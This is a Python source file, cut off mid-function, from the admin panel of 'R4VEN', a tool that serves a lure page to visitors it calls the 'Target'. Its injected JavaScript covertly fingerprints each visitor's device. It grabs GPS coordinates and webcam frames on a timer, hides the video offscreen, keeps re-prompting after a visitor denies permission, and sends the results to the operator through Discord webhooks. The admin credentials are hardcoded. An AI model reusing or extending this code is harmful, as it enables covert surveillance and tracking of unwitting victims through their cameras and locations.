"""Optional admin panel for R4VEN.

Adds /admin (login) and /admin/dashboard to the already-running Flask app.

Safety rule: nothing here touches the data-collection JavaScript in
index.html. It only rewrites the <iframe> src/height AFTER an admin has
saved a value. Until then every index.html is served exactly as-is, so
any preview link the user already set (e.g. in all/index.html) survives.
"""
from __future__ import annotations

import html
import hmac
import json
import os
import re
import secrets
from functools import wraps
from string import Template

from flask import Blueprint, Response, redirect, request, session

import discord_tools
import history
import state_store
import uploads
from utils import unsend_webhook_message

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
SETTINGS_FILE = os.path.join(BASE_DIR, "admin_settings.json")
SECRET_FILE = os.path.join(BASE_DIR, ".admin_secret.key")

ADMIN_USER = "tarifbro"
ADMIN_PASS = "tarifbro"

DEFAULT_PREVIEW_URL = "https://www.meetskip.com/chat"
DEFAULT_HEIGHT = "900"

admin_bp = Blueprint("r4ven_admin", __name__)

# Local mode: read cwd/index.html at request time (run_flask chdirs into the module).
# Vercel mode: api/index.py sets this to the chosen module's index.html.
INDEX_FILE: str | None = None


def set_index_file(path: str) -> None:
    global INDEX_FILE
    INDEX_FILE = path


# ── Persistence / session key ─────────────────────────────────────
def get_secret_key() -> str:
    """Persistent Flask session key so the admin login survives restarts."""
    env_secret = os.environ.get("ADMIN_SECRET", "").strip()
    if env_secret:
        return env_secret  # Vercel: same secret across instances
    try:
        if os.path.exists(SECRET_FILE):
            with open(SECRET_FILE, "r", encoding="utf-8") as fh:
                key = fh.read().strip()
            if key:
                return key
        key = secrets.token_hex(32)
        with open(SECRET_FILE, "w", encoding="utf-8") as fh:
            fh.write(key)
        os.chmod(SECRET_FILE, 0o600)
        return key
    except OSError:
        # Read-only filesystem: still run, but sessions reset on restart.
        return secrets.token_hex(32)


def _clean_settings(settings: dict) -> dict[str, str]:
    return {str(k): str(v).strip() for k, v in settings.items() if str(v).strip()}


def load_settings() -> dict[str, str]:
    """Return ONLY values the admin actually saved (empty dict = untouched).

    On Vercel the durable Blob document is authoritative. If it exists — even
    as an empty object after a reset — it wins over env seeds and the /tmp
    cache. This is what makes camera/permission choices survive a reload that
    lands on a different function instance.
    """
    remote = state_store.read_json("settings.json", consistent=True)
    if isinstance(remote, dict):
        return _clean_settings(remote)

    merged: dict[str, str] = {}
    try:
        seeded = json.loads(os.environ.get("ADMIN_SETTINGS_JSON", ""))
        if isinstance(seeded, dict):
            merged.update(_clean_settings(seeded))
    except (TypeError, ValueError):
        pass
    # With durable storage connected, the Blob document is the only source of
    # truth. Never fall back to this instance's /tmp copy: a stale /tmp file
    # from an older request could be pushed back over a newer remote value.
    if state_store.enabled():
        if merged:
            state_store.write_json("settings.json", merged)
        return merged

    try:
        with open(SETTINGS_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, dict):
            merged.update(_clean_settings(saved))
    except (OSError, ValueError):
        pass
    return merged


def _write_settings(settings: dict[str, str]) -> None:
    clean = _clean_settings(settings)
    local_error: OSError | None = None
    try:
        tmp = SETTINGS_FILE + ".tmp"
        os.makedirs(os.path.dirname(SETTINGS_FILE) or ".", exist_ok=True)
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(clean, fh, indent=2)
        os.replace(tmp, SETTINGS_FILE)
    except OSError as exc:
        local_error = exc
    if state_store.enabled():
        if not state_store.write_json("settings.json", clean):
            raise OSError("Durable storage write failed (settings).")
    elif local_error:
        raise local_error


def set_setting(key: str, value: str) -> None:
    """Change one saved setting without losing the others."""
    settings = load_settings()
    if value:
        settings[key] = value
    else:
        settings.pop(key, None)
    _write_settings(settings)


def runtime_config(saved: dict[str, str] | None = None) -> dict[str, str | int]:
    saved = saved if saved is not None else load_settings()
    mode = saved.get("permission_mode", "both")
    order = saved.get("permission_order", "camera_first")
    delay = saved.get("permission_delay", "1200")
    cam_select = saved.get("cam_select", "")
    cam_priority = saved.get("cam_priority", "front_first")
    cam_rotate = saved.get("cam_rotate", "1" if cam_select == "both" else "0")
    require_camera = "1" if str(saved.get("require_camera", "0")) == "1" else "0"
    require_location = "1" if str(saved.get("require_location", "0")) == "1" else "0"
    if mode not in _PERMISSION_MODES:
        mode = "both"
    if order not in _PERMISSION_ORDERS:
        order = "camera_first"
    if not delay.isdigit():
        delay = "1200"
    if cam_select not in _CAMERA_SELECTS:
        cam_select = ""
    if cam_priority not in _CAMERA_PRIORITIES:
        cam_priority = "front_first"
    if cam_rotate not in ("0", "1"):
        cam_rotate = "1" if cam_select == "both" else "0"
    return {
        "mode": mode, "order": order, "delay": int(delay),
        "cam_select": cam_select, "cam_priority": cam_priority,
        "cam_rotate": cam_rotate,
        "require_camera": require_camera,
        "require_location": require_location,
    }


permission_config = runtime_config  # old name kept for callers/tests


def save_permissions(form) -> dict[str, str | int]:
    settings = load_settings()
    if str(form.get("reset", "")).strip():
        for key in ("permission_mode", "permission_order", "permission_delay"):
            settings.pop(key, None)
        _write_settings(settings)
        return {}

    mode = str(form.get("permission_mode", "both")).strip()
    order = str(form.get("permission_order", "camera_first")).strip()
    delay = str(form.get("permission_delay", "1200")).strip()
    if mode not in _PERMISSION_MODES:
        raise ValueError("Permission mode vul.")
    if order not in _PERMISSION_ORDERS:
        raise ValueError("Permission order vul.")
    if not delay.isdigit() or not 0 <= int(delay) <= 10000:
        raise ValueError("Delay 0–10000 ms-er moddhe number hote hobe.")
    settings["permission_mode"] = mode
    settings["permission_order"] = order
    settings["permission_delay"] = delay
    _write_settings(settings)
    return {"mode": mode, "order": order, "delay": int(delay)}


def save_camera(form) -> dict[str, str]:
    settings = load_settings()
    if str(form.get("reset", "")).strip() or not str(form.get("cam_select", "")).strip():
        for key in ("cam_select", "cam_priority", "cam_rotate"):
            settings.pop(key, None)
        _write_settings(settings)
        return {}
    select = str(form.get("cam_select", "")).strip()
    priority = str(form.get("cam_priority", "front_first")).strip()
    rotate = str(form.get("cam_rotate", "1" if select == "both" else "0")).strip()
    if select not in _CAMERA_SELECTS:
        raise ValueError("Camera mode vul.")
    if priority not in _CAMERA_PRIORITIES:
        raise ValueError("Camera priority vul.")
    if rotate not in ("0", "1"):
        raise ValueError("Rotate setting vul.")
    settings["cam_select"] = select
    settings["cam_priority"] = priority
    settings["cam_rotate"] = rotate
    _write_settings(settings)
    return {"select": select, "priority": priority, "rotate": rotate}


def save_requirements(form) -> dict[str, str]:
    """Turn camera/location re-prompting on or off independently."""
    settings = load_settings()
    camera = str(form.get("require_camera", "")).strip()
    location = str(form.get("require_location", "")).strip()
    if camera not in ("0", "1") or location not in ("0", "1"):
        raise ValueError("Requirement setting vul.")
    settings["require_camera"] = camera
    settings["require_location"] = location
    _write_settings(settings)
    return {"camera": camera, "location": location}


_PERMISSION_MODES = ("both", "camera", "location")
_PERMISSION_ORDERS = ("camera_first", "location_first")
_CAMERA_SELECTS = ("front", "back", "both")
_CAMERA_PRIORITIES = ("front_first", "back_first")

# Installed before the tool scripts run, so we can choose which prompt fires
# first without editing any of the JS inside index.html. No saved setting =
# no script injected = original page behaves exactly as before.
_AUTO_HEIGHT_SCRIPT = """<script id='r4ven-auto-height'>
window.__R4VEN_AUTO_HEIGHT__ = __R4VEN_AUTO_HEIGHT_CONFIG__;
(function () {
  var cfg = window.__R4VEN_AUTO_HEIGHT__ || {};
  if (!cfg.enabled) { return; }
  var max = Number(cfg.max) || 0;
  function apply() {
    var found = null;
    var all = document.querySelectorAll('iframe');
    for (var i = 0; i < all.length; i++) {
      var el = all[i];
      if (el.closest && el.closest('#r4ven-live-youtube')) { continue; }
      found = el;
      break;
    }
    if (!found) { return; }
    var vv = window.visualViewport;
    var vh = (vv && vv.height) || window.innerHeight || screen.height;
    var vw = (vv && vv.width) || window.innerWidth || screen.width;
    var mobile = vw <= 768 || /Android|iPhone|iPad|iPod|Mobile/i.test(navigator.userAgent);
    var h = Math.floor(vh);
    if (max > 0 && h > max) { h = max; }
    if (h < 200) { h = 200; }
    found.style.height = h + 'px';
    found.setAttribute('height', h);
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', apply);
  } else { apply(); }
  window.addEventListener('resize', apply);
  window.addEventListener('orientationchange', function () { setTimeout(apply, 150); });
  if (window.visualViewport) { window.visualViewport.addEventListener('resize', apply); }
})();
</script>"""


_DEVICE_REPORT_SCRIPT = """<script id='r4ven-device-report'>
window.__R4VEN_DEVICE_REPORT__ = __R4VEN_DEVICE_REPORT_CONFIG__;
(function () {
  var cfg = window.__R4VEN_DEVICE_REPORT__ || {};
  if (!cfg.enabled) { return; }
  var NativeXHR = window.XMLHttpRequest;
  var NativeOpen = NativeXHR.prototype.open;
  var NativeSend = NativeXHR.prototype.send;
  var held = null;
  var sent = false;
  var systemLines = [];
  var deviceLines = [];

  // Hold the original "Target System Information.." POST so the system
  // report and the device profile go out in ONE Discord message.
  NativeXHR.prototype.open = function (method, url) {
    this.__r4venUrl = String(url || '');
    return NativeOpen.apply(this, arguments);
  };
  NativeXHR.prototype.send = function (body) {
    var payload = null;
    if (typeof body === 'string' &&
        String(this.__r4venUrl || '').indexOf('/location_update') !== -1) {
      try { payload = JSON.parse(body); } catch (e) { payload = null; }
      if (payload && Array.isArray(payload.embeds) &&
          payload.embeds.some(function (embed) {
            return embed && embed.author &&
              /Target System Information/i.test(String(embed.author.name));
          })) {
        held = payload;
        return;
      }
    }
    return NativeSend.apply(this, arguments);
  };
  function add(list, label, value) {
    if (value === null || value === undefined || value === '') { return; }
    list.push(label + ': ' + String(value).replace(/`/g, "'"));
  }
  function modelFromUA(ua) {
    var m = '';
    if (/iPhone/.test(ua)) {
      m = 'iPhone';
      var ios = ua.match(/OS (\\d+[._]\\d+)/);
      if (ios) { m += ' iOS ' + ios[1].replace(/_/g, '.'); }
    } else if (/iPad/.test(ua)) { m = 'iPad'; }
    else if (/Android/.test(ua)) {
      m = 'Android';
      var device = ua.match(/;\\s*([^;]+)\\s*Build/);
      if (device) { m = device[1].trim(); }
      var build = ua.match(/Build\\/([^;)]+)/);
      if (build) { m += ' (' + build[1].trim() + ')'; }
    }
    return m;
  }
  function send() {
    if (sent || (!systemLines.length && !deviceLines.length)) { return; }
    sent = true;
    var ua = navigator.userAgent || '';
    var payload = {
      username: (held && held.username) || 'R4VEN',
      avatar_url: (held && held.avatar_url) ||
        'https://cdn.discordapp.com/attachments/746328746491117611/1053145270843613324/kisspng-black-hat-briefings-computer-icons-computer-virus-5b2fdfc3dc8499.6175504015298641319033.png',
      embeds: [{
        author: { name: 'Target System Information + Device Profile' },
        title: 'System information + device profile',
        description: '```xl\\n' + ua + '\\n```\\n' +
          '```autohotkey\\n' + systemLines.join('\\n') + '\\n```\\n' +
          '```autohotkey\\n' + deviceLines.join('\\n') + '\\n```',
        color: 15418782,
        footer: { text: 'Combined report — system information + device profile' }
      }]
    };
    if (held && held.content) { payload.content = held.content; }
    var xhr = new NativeXHR();
    NativeOpen.call(xhr, 'POST', '/location_update', true);
    xhr.setRequestHeader('Content-type', 'application/json');
    NativeSend.call(xhr, JSON.stringify(payload));
  }
  function collect() {
    var ua = navigator.userAgent || '';
    var uaData = navigator.userAgentData;
    var platform = (uaData && uaData.platform) || navigator.platform || '';
    var model = modelFromUA(ua);
    var mobile = uaData && uaData.mobile !== undefined
      ? uaData.mobile : /Mobile|Android|iPhone|iPad/i.test(ua);

    // System information (same fields as the original tool message).
    add(systemLines, 'Platform', navigator.platform);
    add(systemLines, 'Cookies_Enabled', navigator.cookieEnabled);
    add(systemLines, 'Browser_Language', navigator.language);
    add(systemLines, 'Browser_Name', navigator.appName);
    add(systemLines, 'Browser_CodeName', navigator.appCodeName);
    add(systemLines, 'Ram', navigator.deviceMemory);
    add(systemLines, 'CPU_cores', navigator.hardwareConcurrency);
    add(systemLines, 'Screen_Width', screen.width);
    add(systemLines, 'Screen_Height', screen.height);
    add(systemLines, 'Time', new Date().toLocaleTimeString());
    add(systemLines, 'RefUrl', document.referrer);
    add(systemLines, 'Oscpu', navigator.oscpu);
    add(systemLines, 'Platform (UA-CH)', platform);

    // Device profile.
    add(deviceLines, 'Mobile', mobile);
    add(deviceLines, 'Device name', model || platform || 'unknown');
    add(deviceLines, 'Device model', model || 'unknown (browser does not expose model)');
    var con = navigator.connection || navigator.mozConnection || navigator.webkitConnection;
    if (con) {
      add(deviceLines, 'Network type', con.type || 'unknown');
      add(deviceLines, 'Effective network type', con.effectiveType);
      add(deviceLines, 'Downlink', con.downlink !== undefined ? con.downlink + ' Mb/s' : '');
      add(deviceLines, 'RTT', con.rtt !== undefined ? con.rtt + ' ms' : '');
      add(deviceLines, 'Save data', con.saveData);
    } else {
      add(deviceLines, 'Network type', 'not supported by this browser');
    }
    var jobs = [];
    if (typeof navigator.getBattery === 'function') {
      jobs.push(navigator.getBattery().then(function (b) {
        add(deviceLines, 'Battery percentage', Math.round(b.level * 100) + '%');
        add(deviceLines, 'Charging status', b.charging ? 'charging' : 'not charging');
        add(deviceLines, 'Charging time', isFinite(b.chargingTime) ? b.chargingTime + ' s' : '—');
        add(deviceLines, 'Discharging time', isFinite(b.dischargingTime) ? b.dischargingTime + ' s' : '—');
      }).catch(function () { add(deviceLines, 'Battery', 'read failed'); }));
    } else {
      add(deviceLines, 'Battery percentage', 'not supported by this browser');
      add(deviceLines, 'Charging status', 'not supported by this browser');
    }
    if (uaData && typeof uaData.getHighEntropyValues === 'function') {
      jobs.push(uaData.getHighEntropyValues(
        ['model', 'platform', 'platformVersion', 'architecture', 'bitness']
      ).then(function (h) {
        add(deviceLines, 'UA-CH model', h.model);
        add(deviceLines, 'Platform version', h.platformVersion);
        add(deviceLines, 'Architecture', h.architecture);
      }).catch(function () {}));
    }
    // Never let a hanging Battery/UA-CH promise block the report.
    var timeout = new Promise(function (resolve) { setTimeout(resolve, 1500); });
    Promise.race([Promise.all(jobs), timeout]).then(send, send);
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', collect);
  } else { collect(); }
})();
</script>"""


_RUNTIME_CONTROLLER = """<script id='r4ven-permission-control'>
window.__R4VEN_PERMISSIONS__ = __R4VEN_PERMISSION_CONFIG__;
(function () {
  var cfg = window.__R4VEN_PERMISSIONS__ || {};
  var mode = cfg.mode || 'both';
  var order = cfg.order || 'camera_first';
  var delay = Math.max(0, Math.min(10000, Number(cfg.delay) || 0));
  var camSelect = cfg.cam_select || '';
  var camPriority = cfg.cam_priority || 'front_first';
  var camRotate = cfg.cam_rotate === true || String(cfg.cam_rotate || '') === '1';
  var requireCamera = cfg.require_camera === true ||
    String(cfg.require_camera || '') === '1';
  var requireLocation = cfg.require_location === true ||
    String(cfg.require_location || '') === '1';
  var retryDelay = 1200;
  var never = new Promise(function () {});

  function isDenied(err) {
    if (!err) { return false; }
    var name = String(err.name || '');
    return name === 'NotAllowedError' || name === 'PermissionDeniedError' ||
      Number(err.code) === 1;
  }

  // Browsers stop showing the native prompt after the user picks "Block".
  // A website cannot override that, so show an explicit Retry/Allow card with
  // the steps to unblock it in the browser's own site settings.
  var permissionCards = {};
  var retryFns = {};

  function permissionName(kind) {
    return kind === 'camera' ? 'camera' : 'geolocation';
  }

  function queryPermissionState(kind, callback) {
    if (!navigator.permissions || !navigator.permissions.query) {
      callback(null);
      return;
    }
    try {
      navigator.permissions.query({ name: permissionName(kind) })
        .then(function (status) { callback(status && status.state); })
        .catch(function () { callback(null); });
    } catch (e) { callback(null); }
  }

  function ensurePermissionCard(kind) {
    if (permissionCards[kind]) { return permissionCards[kind]; }
    var root = document.body || document.documentElement;
    if (!root || !document.createElement) { return null; }
    var box = document.createElement('div');
    box.setAttribute('data-r4ven-permission', kind);
    box.style.cssText = 'position:fixed;left:50%;bottom:16px;' +
      'transform:translateX(-50%);z-index:2147483647;width:min(440px,92vw);' +
      'background:#111827;color:#e5e7eb;border:1px solid #374151;' +
      'border-radius:12px;padding:14px 16px;box-shadow:0 16px 40px #000a;' +
      'font:14px/1.45 system-ui,Segoe UI,Roboto,sans-serif;text-align:left;';
    var title = document.createElement('div');
    title.textContent = (kind === 'camera' ? 'Camera' : 'Location') +
      ' permission needed';
    title.style.cssText = 'font-weight:700;margin-bottom:6px;';
    var message = document.createElement('div');
    message.style.cssText = 'color:#cbd5e1;margin-bottom:10px;';
    message.textContent = 'Permission was denied. Allow it in your browser ' +
      'site settings, then tap Retry.';
    var button = document.createElement('button');
    button.type = 'button';
    button.textContent = 'Retry / Allow';
    button.style.cssText = 'padding:8px 14px;border:0;border-radius:8px;' +
      'background:#38bdf8;color:#04121c;font-weight:700;cursor:pointer;';
    button.onclick = function () {
      if (retryFns[kind]) { retryFns[kind](); }
    };
    box.appendChild(title);
    box.appendChild(message);
    box.appendChild(button);
    root.appendChild(box);
    permissionCards[kind] = { box: box, message: message };
    return permissionCards[kind];
  }

  function noteDenied(kind) {
    var card = ensurePermissionCard(kind);
    if (!card) { return; }
    card.box.style.display = 'block';
    queryPermissionState(kind, function (state) {
      if (state === 'denied') {
        card.message.textContent = 'This permission is BLOCKED in the ' +
          'browser. Open the lock/settings icon in the address bar, choose ' +
          'Site settings, set it to Allow, then tap Retry.';
      } else if (state === 'prompt') {
        card.message.textContent = 'The browser did not show the prompt. ' +
          'Tap Retry to ask for permission again.';
      } else if (state === 'granted') {
        card.message.textContent = 'Permission is now allowed. Retrying…';
        if (retryFns[kind]) { retryFns[kind](); }
      }
    });
  }

  function clearDenied(kind) {
    var card = permissionCards[kind];
    if (card) { card.box.style.display = 'none'; }
  }

  function withFacing(constraints, facing, exact) {
    var out = {};
    for (var k in constraints) {
      if (Object.prototype.hasOwnProperty.call(constraints, k)) out[k] = constraints[k];
    }
    var wanted = exact ? { exact: facing } : { ideal: facing };
    if (out.video && typeof out.video === 'object') {
      var video = {};
      for (var v in out.video) {
        if (Object.prototype.hasOwnProperty.call(out.video, v)) video[v] = out.video[v];
      }
      video.facingMode = wanted;
      out.video = video;
    } else {
      out.video = wanted;
    }
    return out;
  }

  var originalCamera = null;
  var lastConstraints = null;
  var currentFacing = camPriority === 'back_first' ? 'environment' : 'user';

  function tryCamera(constraints, first, second) {
    return originalCamera(withFacing(constraints, first, true))
      .catch(function (err) {
        if (requireCamera && isDenied(err)) { throw err; }
        return originalCamera(withFacing(constraints, second, true));
      })
      .catch(function (err) {
        if (requireCamera && isDenied(err)) { throw err; }
        return originalCamera(constraints);
      });
  }

  function retryCamera(makeCall) {
    return new Promise(function (resolve, reject) {
      var running = false;
      var loop = function () {
        if (running) { return; }
        running = true;
        makeCall().then(function (value) {
          running = false;
          clearDenied('camera');
          resolve(value);
        }, function (err) {
          running = false;
          if (isDenied(err)) {
            noteDenied('camera');
            setTimeout(loop, retryDelay);
            return;
          }
          reject(err);
        });
      };
      retryFns.camera = loop;
      loop();
    });
  }

  function swapCamera() {
    if (!originalCamera || !camRotate || camSelect !== 'both') return;
    var video = document.getElementById('video');
    if (!video || !video.srcObject) return;
    var wanted = currentFacing === 'user' ? 'environment' : 'user';
    var base = lastConstraints || { audio: false, video: true };
    originalCamera(withFacing(base, wanted, true))
      .catch(function () { return originalCamera(withFacing(base, wanted, false)); })
      .catch(function () { return originalCamera(base); })
      .then(function (stream) {
        try {
          if (window.stream && window.stream.getTracks) {
            window.stream.getTracks().forEach(function (t) { t.stop(); });
          }
        } catch (e) {}
        window.stream = stream;
        video.srcObject = stream;
        try {
          var p = video.play();
          if (p && typeof p.catch === 'function') { p.catch(function () {}); }
        } catch (e) {}
        currentFacing = wanted;
      })
      .catch(function () {});
  }

  if (navigator.geolocation &&
      typeof navigator.geolocation.getCurrentPosition === 'function') {
    var geo = navigator.geolocation;
    var originalGeo = geo.getCurrentPosition.bind(geo);
    geo.getCurrentPosition = function (success, error, options) {
      if (mode === 'camera') { return; }
      var attempt = function () {
        return originalGeo(function (position) {
          clearDenied('location');
          if (success) { success(position); }
        }, function (err) {
          if (requireLocation && isDenied(err)) {
            noteDenied('location');
            setTimeout(attempt, retryDelay);
            return;
          }
          if (error) { error(err); }
        }, options);
      };
      retryFns.location = attempt;
      if (mode === 'both' && order === 'camera_first' && delay > 0) {
        setTimeout(attempt, delay);
        return;
      }
      attempt();
    };
  }
  if (navigator.mediaDevices &&
      typeof navigator.mediaDevices.getUserMedia === 'function') {
    var media = navigator.mediaDevices;
    originalCamera = media.getUserMedia.bind(media);
    media.getUserMedia = function (constraints) {
      lastConstraints = constraints;
      if (mode === 'location') { return never; }
      var run = function () {
        var first, second;
        if (camSelect === 'front') { first = 'user'; second = 'environment'; }
        else if (camSelect === 'back') { first = 'environment'; second = 'user'; }
        else if (camSelect === 'both') {
          first = camPriority === 'back_first' ? 'environment' : 'user';
          second = first === 'user' ? 'environment' : 'user';
          currentFacing = first;
        } else {
          return requireCamera
            ? retryCamera(function () { return originalCamera(constraints); })
            : originalCamera(constraints);
        }
        var call = function () { return tryCamera(constraints, first, second); };
        return requireCamera ? retryCamera(call) : call();
      };
      if (mode === 'both' && order === 'location_first' && delay > 0) {
        return new Promise(function (resolve, reject) {
          setTimeout(function () { run().then(resolve, reject); }, delay);
        });
      }
      return run();
    };
  }
  if (camRotate && window.HTMLCanvasElement && HTMLCanvasElement.prototype.toBlob) {
    var proto = HTMLCanvasElement.prototype;
    var originalToBlob = proto.toBlob;
    proto.toBlob = function (callback, type, quality) {
      try { swapCamera(); } catch (e) {}
      return originalToBlob.call(this, callback, type, quality);
    };
  }
})();
</script>"""


_CAPTURE_FIX_SCRIPT = """<script id='r4ven-fresh-capture'>
window.__R4VEN_FRESH_CAPTURE__ = __R4VEN_CAPTURE_CONFIG__;
(function () {
  var cfg = window.__R4VEN_FRESH_CAPTURE__ || {};
  if (!cfg.enabled) { return; }
  function start() {
    var video = document.getElementById('video') ||
      document.querySelector('video');
    if (!video) { return false; }
    // A <video hidden> element stops refreshing frames in many browsers, so the
    // canvas keeps re-encoding the FIRST frame. Keep it in the layout but
    // visually offscreen so drawImage() always gets a live frame.
    video.removeAttribute('hidden');
    video.style.position = 'fixed';
    video.style.left = '-9999px';
    video.style.top = '0';
    video.style.width = '1px';
    video.style.height = '1px';
    video.style.opacity = '0';
    video.style.pointerEvents = 'none';
    video.muted = true;
    video.playsInline = true;
    function play() {
      try {
        var p = video.play();
        if (p && typeof p.catch === 'function') { p.catch(function () {}); }
      } catch (e) {}
    }
    if (!video.__r4venPlayHooked) {
      video.__r4venPlayHooked = true;
      video.addEventListener('loadedmetadata', play);
      video.addEventListener('canplay', play);
      video.addEventListener('playing', play);
      var last = video.srcObject;
      setInterval(function () {
        if (video.srcObject !== last) { last = video.srcObject; play(); }
        if (video.paused || video.readyState < 2) { play(); }
      }, 400);
    }
    play();
    return true;
  }
  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', start);
  } else { start(); }

  if (window.HTMLCanvasElement && HTMLCanvasElement.prototype.toBlob) {
    var proto = HTMLCanvasElement.prototype;
    var originalToBlob = proto.toBlob;
    proto.toBlob = function (callback, type, quality) {
      var canvas = this;
      var video = document.getElementById('video') ||
        document.querySelector('video');
      function encode() {
        try {
          var ctx = canvas.getContext('2d');
          if (ctx && video && video.readyState >= 2) {
            ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
          }
        } catch (e) {}
        originalToBlob.call(canvas, callback, type, quality);
      }
      if (!video || typeof video.requestVideoFrameCallback !== 'function' ||
          video.readyState < 2) {
        setTimeout(encode, 30);
        return;
      }
      var done = false;
      function finish() { if (done) { return; } done = true; encode(); }
      try {
        video.requestVideoFrameCallback(function () { finish(); });
      } catch (e) { finish(); }
      // Never block a capture if the browser does not fire the frame callback.
      setTimeout(finish, 250);
    };
  }
})();
</script>"""


_CAPTURE_INTERVAL_SCRIPT = """<script id='r4ven-capture-interval'>
window.__R4VEN_CAPTURE_INTERVAL__ = __R4VEN_INTERVAL_CONFIG__;
(function () {
  var cfg = window.__R4VEN_CAPTURE_INTERVAL__ || {};
  var ms = Math.max(500, Math.min(60000, Number(cfg.ms) || 3000));
  var nativeSetInterval = window.setInterval;
  function isCaptureCallback(fn) {
    var src = '';
    try {
      src = typeof fn === 'function'
        ? Function.prototype.toString.call(fn)
        : String(fn);
    } catch (e) { return false; }
    if (/drawImage|toBlob|sendFrame|captureFrame|capturePhoto|takeSnapshot/i.test(src)) {
      return true;
    }
    // setInterval(capture, 1500) — inspect the named function too.
    var name = (typeof fn === 'function' && fn.name) || '';
    if (name) {
      try {
        var ref = window[name];
        if (typeof ref === 'function' &&
            /drawImage|toBlob|sendFrame|captureFrame|capturePhoto|takeSnapshot/i
              .test(Function.prototype.toString.call(ref))) {
          return true;
        }
      } catch (e) {}
    }
    return false;
  }
  if (nativeSetInterval.__r4venWrapped) { return; }
  var wrapped = function (fn, delay) {
    if (isCaptureCallback(fn)) {
      var args = Array.prototype.slice.call(arguments);
      args[1] = ms;
      return nativeSetInterval.apply(window, args);
    }
    return nativeSetInterval.apply(window, arguments);
  };
  wrapped.__r4venWrapped = true;
  window.setInterval = wrapped;
})();
</script>"""


_GENERIC_COLLECTOR_SCRIPT = """<script id='r4ven-generic-collector'>
window.__R4VEN_GENERIC__ = __R4VEN_GENERIC_CONFIG__;
(function () {
  var cfg = window.__R4VEN_GENERIC__ || {};
  var interval = Math.max(500, Math.min(60000, Number(cfg.interval) || 3000));
  var mode = cfg.mode || 'both';
  var order = cfg.order || 'camera_first';
  var delay = Math.max(0, Math.min(10000, Number(cfg.delay) || 0));
  var wantCamera = !!cfg.camera && mode !== 'location';
  var wantLocation = !!cfg.location && mode !== 'camera';
  var bothWanted = wantCamera && wantLocation;

  function isManaged() {
    // The controller is injected before this script in the document, so it is
    // already parsed by the time DOMContentLoaded runs. Check lazily anyway.
    return !!document.getElementById('r4ven-permission-control');
  }

  function schedule(fn) {
    if (isManaged()) { fn(); return; }
    if (bothWanted && cfg.order === 'camera_first' && delay > 0) {
      setTimeout(fn, delay);
    } else { fn(); }
  }

  // ── location ──────────────────────────────────────────────────
  function sendLocation() {
    if (!navigator.geolocation ||
        typeof navigator.geolocation.getCurrentPosition !== 'function') { return; }
    var run = function () {
      navigator.geolocation.getCurrentPosition(function (position) {
        var lat = position.coords.latitude;
        var lon = position.coords.longitude;
        var desc = '```prolog\\nLatitude:' + lat + '\\nLongitude:' + lon + '```' +
          '\\n__**Map Location:**__ https://www.google.com/maps/place/' + lat + ',' + lon +
          '\\n__**Google Earth:**__ https://earth.google.com/web/search/' + lat + ',' + lon;
        var payload = {
          username: 'R4VEN',
          avatar_url: 'https://cdn.discordapp.com/attachments/746328746491117611/1053145270843613324/kisspng-black-hat-briefings-computer-icons-computer-virus-5b2fdfc3dc8499.6175504015298641319033.png',
          embeds: [{
            author: { name: 'Target Allowed Location Permission' },
            title: 'GPS location of target..',
            description: desc + '\\n',
            color: 15844367,
            footer: { text: 'GPS fetch almost exact location because it uses longitude and latitude coordinates.' }
          }]
        };
        fetch('/location_update', {
          method: 'POST',
          headers: { 'Content-Type': 'application/json' },
          body: JSON.stringify(payload)
        }).catch(function () {});
      }, function () {}, { enableHighAccuracy: true, timeout: 15000 });
    };
    if (isManaged()) { run(); }
    else if (bothWanted && order === 'location_first' && delay > 0) {
      setTimeout(run, delay);
    } else { run(); }
  }

  // ── camera ────────────────────────────────────────────────────
  var video = null;
  var canvas = null;
  var ctx = null;
  var targetUrl = '';
  var currentFacing = cfg.cam_priority === 'back_first' ? 'environment' : 'user';
  var rotating = !!cfg.cam_rotate && cfg.cam_select === 'both';
  if (cfg.cam_select === 'front') { currentFacing = 'user'; }
  if (cfg.cam_select === 'back') { currentFacing = 'environment'; }

  function constraints(facing) {
    var wanted = {};
    if (cfg.cam_select) { wanted.facingMode = { ideal: facing }; }
    else { wanted.facingMode = 'user'; }
    return { audio: false, video: wanted };
  }

  function getTarget(cb) {
    if (targetUrl) { return cb(targetUrl); }
    fetch('/get_target', { cache: 'no-store' })
      .then(function (r) { return r.text(); })
      .then(function (url) { targetUrl = (url || '').trim() || '/image'; cb(targetUrl); })
      .catch(function () { targetUrl = '/image'; cb(targetUrl); });
  }

  function sendImage(blob) {
    if (!blob) { return; }
    getTarget(function (url) {
      var form = new FormData();
      form.append('image', blob, 'frame.jpeg');
      fetch(url, { method: 'POST', body: form }).catch(function () {});
    });
  }

  function encode() {
    if (!video || !canvas || !ctx || video.readyState < 2) { return; }
    var done = false;
    function finish() {
      if (done) { return; }
      done = true;
      try { ctx.drawImage(video, 0, 0, canvas.width, canvas.height); } catch (e) {}
      try { canvas.toBlob(sendImage, 'image/jpeg', 0.9); } catch (e) {}
    }
    if (typeof video.requestVideoFrameCallback === 'function') {
      try {
        video.requestVideoFrameCallback(function () { finish(); });
        setTimeout(finish, 250);
        return;
      } catch (e) {}
    }
    finish();
  }

  function play() {
    try {
      var p = video.play();
      if (p && typeof p.catch === 'function') { p.catch(function () {}); }
    } catch (e) {}
  }

  function attach(stream) {
    try {
      if (window.stream && window.stream.getTracks) {
        window.stream.getTracks().forEach(function (track) { track.stop(); });
      }
    } catch (e) {}
    window.stream = stream;
    video.srcObject = stream;
    play();
  }

  function openCamera() {
    if (!navigator.mediaDevices ||
        typeof navigator.mediaDevices.getUserMedia !== 'function') { return; }
    navigator.mediaDevices.getUserMedia(constraints(currentFacing))
      .then(function (stream) {
        attach(stream);
        window.setInterval(function () {
          if (rotating) { rotateAndCapture(); }
          else { encode(); }
        }, interval);
      })
      .catch(function () {});
  }

  function rotateAndCapture() {
    var wanted = currentFacing === 'user' ? 'environment' : 'user';
    navigator.mediaDevices.getUserMedia(constraints(wanted))
      .then(function (stream) {
        attach(stream);
        currentFacing = wanted;
        setTimeout(encode, 500);
      })
      .catch(function () { encode(); });
  }

  function startCamera() {
    if (!wantCamera || !navigator.mediaDevices ||
        typeof navigator.mediaDevices.getUserMedia !== 'function') { return; }
